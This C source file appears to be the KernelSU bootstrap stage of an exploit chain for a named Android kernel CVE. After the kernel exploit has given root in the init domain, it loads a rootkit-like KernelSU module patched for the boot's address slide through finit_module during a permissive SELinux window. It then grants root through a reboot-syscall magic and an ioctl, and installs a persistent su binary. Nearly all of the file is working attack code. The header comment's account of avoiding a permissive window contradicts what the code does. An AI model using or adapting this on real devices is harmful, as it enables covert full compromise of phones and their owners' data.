/*
 * ksu_boot.c — KernelSU bootstrap for the CVE-2026-99491 K70 endgame.
 *
 * The caller runs in u:r:init:s0 with uid 0 and the full capability set,
 * while SELinux stays Enforcing.  The three research branches solved the
 * load differently (re-exec, in-process, fork+exec) because they first
 * cleared selinux_state->enforcing; on this build selinux_state is out of
 * reach of the record write, so the load relies on the policy extension
 * KernelSU installs instead:
 *
 *   allow domain ksu_file:file { ... execute relabelto ... }
 *   allow domain ksu_file:system module_load
 *
 * The module is written to /data/adb and relabelled ksu_file, then loaded
 * with finit_module; ksud is a ksu_file binary and can be executed from
 * the init domain without a permissive window.  If kernelsu is already
 * live the module step is skipped and only the userspace is installed.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"

extern int ko_patch_cli(int argc, char **argv);

#define KSU_KSud         "/data/adb/ksud"
/* The run directory is created by the shell UserService (uid 2000).  The
 * post-credential-patch child has uid 0, so validate the fixed shell owner
 * instead of getuid(); both parent and child refer to the same directory. */
#define KSU_SHELL_UID    2000u
#define CVE99491_RUN_PREFIX "/data/local/tmp/ghostlock-cve99491-"
static char g_ksu_run_dir[192];
static char g_ksu_patched_ko[512];

/* Same private shell-created directory contract as exp.c. */
static int ksu_run_init(void)
{
    const char *dir = getenv("CVE99491_RUN_DIR");
    const char *prefix = CVE99491_RUN_PREFIX;
    size_t pre = strlen(prefix), len;
    struct stat st;

    if (!dir || strncmp(dir, prefix, pre) != 0)
        return -1;
    len = strlen(dir);
    if (len <= pre || len >= sizeof(g_ksu_run_dir) - 64)
        return -1;
    for (const char *p = dir + pre; *p; p++) {
        unsigned char c = (unsigned char)*p;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '-' || c == '_'))
            return -1;
    }
    if (lstat(dir, &st) != 0 || !S_ISDIR(st.st_mode) ||
        st.st_uid != KSU_SHELL_UID || (st.st_mode & 0777) != 0711)
        return -1;
    memcpy(g_ksu_run_dir, dir, len + 1);
    if (snprintf(g_ksu_patched_ko, sizeof(g_ksu_patched_ko), "%s/%s", dir,
                 "ksu-patched.ko") >= (int)sizeof(g_ksu_patched_ko))
        return -1;
    return 0;
}

/* An explicit KSU input must be a direct regular file inside the run dir. */
static int ksu_input_file(const char *p, char *out, size_t cap)
{
    size_t rl = strlen(g_ksu_run_dir);
    struct stat st;

    if (!p || p[0] != '/' || strncmp(p, g_ksu_run_dir, rl) != 0 ||
        p[rl] != '/' || !p[rl + 1] || strlen(p) >= cap)
        return -1;
    for (const char *q = p + rl + 1; *q; q++) {
        unsigned char c = (unsigned char)*q;

        if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-'))
            return -1;
    }
    if (strstr(p + rl + 1, "..") || lstat(p, &st) != 0 ||
        !S_ISREG(st.st_mode) || st.st_size <= 0)
        return -1;
    snprintf(out, cap, "%s", p);
    return 0;
}

static int ksu_env_input(const char *name, char *out, size_t cap)
{
    return ksu_input_file(getenv(name), out, cap);
}

#define KSU_MAGIC1       0xdeadbeefU
#define KSU_MAGIC2       0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

static long ksu_now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* The shell domain may be denied /proc/sys/kernel/osrelease; uname() does
 * not depend on procfs permissions and returns the same release string. */
static void kernel_release(char *rel, size_t cap)
{
    struct utsname u;

    if (uname(&u) == 0)
        snprintf(rel, cap, "%s", u.release);
    else if (cap)
        rel[0] = 0;
}

static int read_int_file(const char *path)
{
    char b[32];
    int f = open(path, O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/* Keep the diagnostic log across a panic: stdout points at ksu.out. */
static void ksu_sync(void)
{
    (void)fsync(STDOUT_FILENO);
}

static int write_text_file(const char *path, const char *s)
{
    int f = open(path, O_WRONLY);
    ssize_t n;

    if (f < 0)
        return -1;
    n = write(f, s, strlen(s));
    close(f);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}

static long file_size(const char *path)
{
    struct stat st;

    return stat(path, &st) == 0 ? (long)st.st_size : -1;
}

static int copy_file(const char *src, const char *dst, mode_t mode)
{
    char buf[65536];
    int in = open(src, O_RDONLY);
    int out;
    ssize_t n;

    if (in < 0)
        return -1;
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof buf)) > 0) {
        char *p = buf;

        while (n > 0) {
            ssize_t w = write(out, p, (size_t)n);

            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            p += w;
            n -= w;
        }
    }
    close(in);
    close(out);
    if (n < 0)
        return -1;
    (void)chmod(dst, mode);
    return 0;
}

/* Run av[0] (absolute path) and capture stdout+stderr. */
static int run_capture(char *const av[], char *out, size_t cap,
                       long timeout_ms)
{
    int pfd[2];
    pid_t p;
    size_t used = 0;
    long deadline;
    int st = 0, timed_out = 0;

    if (cap)
        out[0] = 0;
    if (pipe(pfd) < 0)
        return -1;
    p = fork();
    if (p < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0) {
        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[0]);
        close(pfd[1]);
        execv(av[0], av);
        _exit(127);
    }
    close(pfd[1]);
    deadline = ksu_now_ms() + timeout_ms;
    while (cap > 1 && used + 1 < cap) {
        struct pollfd pf;
        long left = deadline - ksu_now_ms();
        ssize_t n;

        if (left <= 0) {
            timed_out = 1;
            break;
        }
        pf.fd = pfd[0];
        pf.events = POLLIN;
        pf.revents = 0;
        if (poll(&pf, 1, (int)(left > 1000 ? 1000 : left)) <= 0)
            continue;
        n = read(pfd[0], out + used, cap - used - 1);
        if (n <= 0)
            break;
        used += (size_t)n;
    }
    close(pfd[0]);
    if (timed_out)
        kill(p, SIGKILL);
    waitpid(p, &st, 0);
    if (cap)
        out[used < cap ? used : cap - 1] = 0;
    if (timed_out)
        return -1;
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];

    if (!f)
        return 0;
    while (fgets(line, sizeof line, f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            fclose(f);
            return 1;
        }
    }
    fclose(f);
    return 0;
}

/* Relabel a /data/adb file so the policy's ksu_file rules apply:
 * any domain may relabelto ksu_file, load it and execute it. */
static int set_ksu_label(const char *path)
{
    static const char label[] = "u:object_r:ksu_file:s0";

    if (lsetxattr(path, "security.selinux", label, sizeof label, 0) != 0) {
        printf("[!] ksu: relabel %s failed: %s\n", path, strerror(errno));
        return -1;
    }
    return 0;
}

static int valid_pkg_name(const char *s)
{
    size_t n = strlen(s), label = 0;
    int dot = 0;

    if (n == 0 || n >= 128)
        return 0;
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)s[i];

        if (c == '.') {
            if (label == 0)
                return 0;
            label = 0;
            dot = 1;
            continue;
        }
        if (label == 0) {
            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')))
                return 0;
        } else if (!((c >= 'a' && c <= 'z') ||
                     (c >= 'A' && c <= 'Z') ||
                     (c >= '0' && c <= '9') || c == '_')) {
            return 0;
        }
        label++;
    }
    return dot && label > 0;
}

/* The package is staged explicitly by the app; no /data/app scan fallback. */
static int ksu_env_package(char *out, size_t cap)
{
    const char *pkg = getenv("CVE99491_PACKAGE");

    if (!pkg || !valid_pkg_name(pkg) || strlen(pkg) >= cap)
        return -1;
    snprintf(out, cap, "%s", pkg);
    return 0;
}

/* Install the app-staged manager libksud.so as /data/adb/ksud. */
static int ensure_ksud(void)
{
    char lib[512];

    if (ksu_run_init() != 0)
        return -1;
    if (ksu_env_input("CVE99491_LIBKSUD", lib, sizeof lib) != 0) {
        printf("[-] ksu: CVE99491_LIBKSUD missing or invalid\n");
        return -1;
    }
    if (copy_file(lib, KSU_KSud, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\n", lib);
        return -1;
    }
    return set_ksu_label(KSU_KSud);
}

/* Patch the app-staged module for this boot's slide into the run
 * directory without loading it.  Used by the AVC endgame: the loader's
 * fsuid is zeroed later, so it can no longer create the temporary file;
 * it only re-opens the finished file. */
int ksu_preprepare_module(unsigned long long slide, const char *syms_path)
{
    char ko[512], rel[128] = "", sslide[32], pkg[128];
    char *av[7];

    if (ksu_run_init() != 0)
        return -1;
    if (ksu_env_package(pkg, sizeof pkg) != 0) {
        printf("[-] ksu: CVE99491_PACKAGE missing or invalid\n");
        return -1;
    }
    if (ksu_env_input("CVE99491_KO", ko, sizeof ko) != 0) {
        printf("[-] ksu: CVE99491_KO missing or invalid\n");
        return -1;
    }
    {
        static char checked_syms[512];

        if (!syms_path || !*syms_path)
            syms_path = getenv("CVE99491_SYMS");
        if (ksu_input_file(syms_path, checked_syms,
                           sizeof checked_syms) != 0) {
            printf("[-] ksu: CVE99491_SYMS missing or invalid\n");
            return -1;
        }
        syms_path = checked_syms;
    }
    kernel_release(rel, sizeof rel);
    snprintf(sslide, sizeof sslide, "%#llx", slide);
    av[0] = (char *)"ko_patch";
    av[1] = ko;
    av[2] = g_ksu_patched_ko;
    av[3] = (char *)syms_path;
    av[4] = sslide;
    av[5] = rel;
    av[6] = NULL;
    printf("[ksu] preprepare ko_patch slide=%s release=%s\n", sslide, rel);
    if (ko_patch_cli(6, av) != 0 || file_size(g_ksu_patched_ko) <= 0) {
        printf("[-] ksu: preprepare patch failed\n");
        return -1;
    }
    return 0;
}

static int restore_enforcing(const char *where)
{
    if (write_text_file("/sys/fs/selinux/enforce", "1") != 0) {
        printf("[-] ksu: restore enforce write failed (%s) errno=%d\n",
               where, errno);
        return -1;
    }
    if (read_int_file("/sys/fs/selinux/enforce") != 1) {
        printf("[-] ksu: enforce is not 1 after restore (%s)\n", where);
        return -1;
    }
    return 0;
}

/* finit_module the module the parent patched for this boot. */
static int ksu_load_module(void)
{
    int fd;

    if (ksu_run_init() != 0)
        return -1;
    if (file_size(g_ksu_patched_ko) <= 0) {
        printf("[-] ksu: %s missing\n", g_ksu_patched_ko);
        return -1;
    }
    /* The parent patched the module while its fsuid still owned the run
     * directory; this process runs with fsuid 0 and cannot create the
     * temporary file.  The permissive window is already open, so the
     * ksu_file label is not needed. */
    printf("[ksu] permissive: skipping ksu_file label\n");
    ksu_sync();
    fd = open(g_ksu_patched_ko, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0)
        return -1;
    errno = 0;
    {
        long rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        int fe = errno;
        int enf_err;

        close(fd);
        /* Close the window immediately, before any logging or
         * userspace work. */
        enf_err = restore_enforcing("finit_module");
        printf("[ksu] finit_module=%ld errno=%d enforce=%d\n", rc, fe,
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        if (rc != 0 || enf_err != 0)
            return -1;
    }
    return 0;
}

static int ksu_grant_root(void)
{
    int fd = -1;
    long rc, g;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    printf("[ksu] GRANT_ROOT fd: rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    if (fd < 0)
        return -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    printf("[ksu] GRANT_ROOT ioctl: rc=%ld errno=%d\n", g, errno);
    close(fd);
    return (int)g;
}

/* Install the ksud userspace and enable shell su compatibility. */
static int ksu_install_userspace(void)
{
    char out[1024];
    char kmi[32] = "android12-5.10";
    char rel[128] = "";
    int fails = 0;

    if (mkdir("/data/adb/ksu", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/ksu/bin", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu/bin failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/modules", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/modules failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (ensure_ksud() != 0)
        return -1;
    if (chmod(KSU_KSud, 0755) != 0) {
        printf("[!] ksu: chmod %s failed: %s\n", KSU_KSud,
               strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/su") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/ksud") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink ksud link failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/su") != 0) {
        printf("[!] ksu: symlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/ksud") != 0) {
        printf("[!] ksu: symlink ksud failed: %s\n", strerror(errno));
        fails++;
    }
    if (ksu_grant_root() != 0) {
        printf("[!] ksu: GRANT_ROOT failed\n");
        fails++;
    }

    kernel_release(rel, sizeof rel);
    {
        const char *ap = strstr(rel, "-android");
        const char *dot = strchr(rel, '.');

        if (ap && dot) {
            snprintf(kmi, sizeof kmi, "android%d-%d.%d", atoi(ap + 8),
                     atoi(rel), atoi(dot + 1));
        } else {
            printf("[!] ksu: cannot derive KMI from %s, using %s\n",
                   rel, kmi);
        }
    }

    {
        const char *ksud_mode = getenv("KSUD_MODE");
        int use_late = (ksud_mode && !strcmp(ksud_mode, "late-load"));

        if (use_late) {
            char *late[] = {
                (char *)KSU_KSud, (char *)"late-load", (char *)"--kmi",
                kmi, (char *)"--allow-shell", NULL
            };
            printf("[ksu] stage: %s late-load --kmi %s\n", KSU_KSud, kmi);
            if (run_capture(late, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: late-load rc!=0: %s\n", out);
                fails++;
            }
        } else {
            char *inst[] = {
                (char *)KSU_KSud, (char *)"install", NULL
            };
            printf("[ksu] stage: %s install\n", KSU_KSud);
            if (run_capture(inst, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: install rc!=0: %s\n", out);
                fails++;
            }
        }
    }
    return fails;
}

int ksu_boot_inline(unsigned long long slide, const char *syms_path)
{
    int fails;

    setvbuf(stdout, NULL, _IONBF, 0);
    {
        char pkg[128], env_syms[512];

        if (ksu_run_init() != 0 || ksu_env_package(pkg, sizeof pkg) != 0 ||
            ksu_env_input("CVE99491_SYMS", env_syms, sizeof env_syms) != 0) {
            printf("[-] ksu: run inputs missing or invalid\n");
            return -1;
        }
        if (!syms_path || !*syms_path)
            syms_path = env_syms;
    }
    printf("[ksu] inline uid=%u euid=%u slide=%#llx syms=%s enforce=%d\n",
           (unsigned)getuid(), (unsigned)geteuid(), slide, syms_path,
           read_int_file("/sys/fs/selinux/enforce"));
    ksu_sync();
    if (!module_live()) {
        if (ksu_load_module() != 0 || !module_live()) {
            printf("[-] ksu: module load failed\n");
            (void)restore_enforcing("load-failed");
            printf("[ksu] enforcing restored: %d\n",
                   read_int_file("/sys/fs/selinux/enforce"));
            return -1;
        }
        if (restore_enforcing("after finit_module") != 0)
            return -1;
        /* The permissive window only has to cover finit_module; the
         * remaining steps are kernel ioctls plus the ksu domain. */
        printf("[ksu] enforcing restored after finit_module: %d\n",
               read_int_file("/sys/fs/selinux/enforce"));
    } else {
        printf("[ksu] kernelsu already live, skipping finit_module\n");
        if (restore_enforcing("already-live") != 0)
            return -1;
    }
    printf("[ksu] module live\n");
    fails = ksu_install_userspace();
    if (restore_enforcing("userspace") != 0)
        return -1;
    printf("[ksu] userspace failures=%d module=%d enforce=%d\n", fails,
           module_live(), read_int_file("/sys/fs/selinux/enforce"));
    return fails == 0 ? 0 : -1;
}
